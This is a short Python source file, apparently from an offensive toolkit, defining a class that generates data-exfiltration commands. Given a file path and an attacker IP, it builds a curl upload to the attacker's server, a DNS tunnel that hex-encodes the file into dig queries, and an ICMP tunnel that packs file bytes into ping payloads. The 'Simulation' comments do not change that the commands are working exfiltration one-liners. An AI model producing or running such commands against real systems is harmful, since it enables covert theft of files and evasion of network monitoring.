from utils.logger import log_info, log_error, log_warning
import base64

class ExfilChannels:
    def __init__(self, attacker_ip, method="http"):
        self.attacker_ip = attacker_ip
        self.method = method

    def generate_exfil_cmd(self, file_path):
        if self.method == "http":
            return f"curl -X POST -F 'data=@{file_path}' http://{self.attacker_ip}/upload"
        elif self.method == "dns":
            # Simulation: Hex encode and dig
            return f"for line in $(cat {file_path} | xxd -p); do dig $line.exfil.{self.attacker_ip}; done"
        elif self.method == "icmp":
            # Simulation: Ping loop
            return f"cat {file_path} | xxd -p -c 16 | while read line; do ping -c 1 -p $line {self.attacker_ip}; done"
        return "Unknown method"
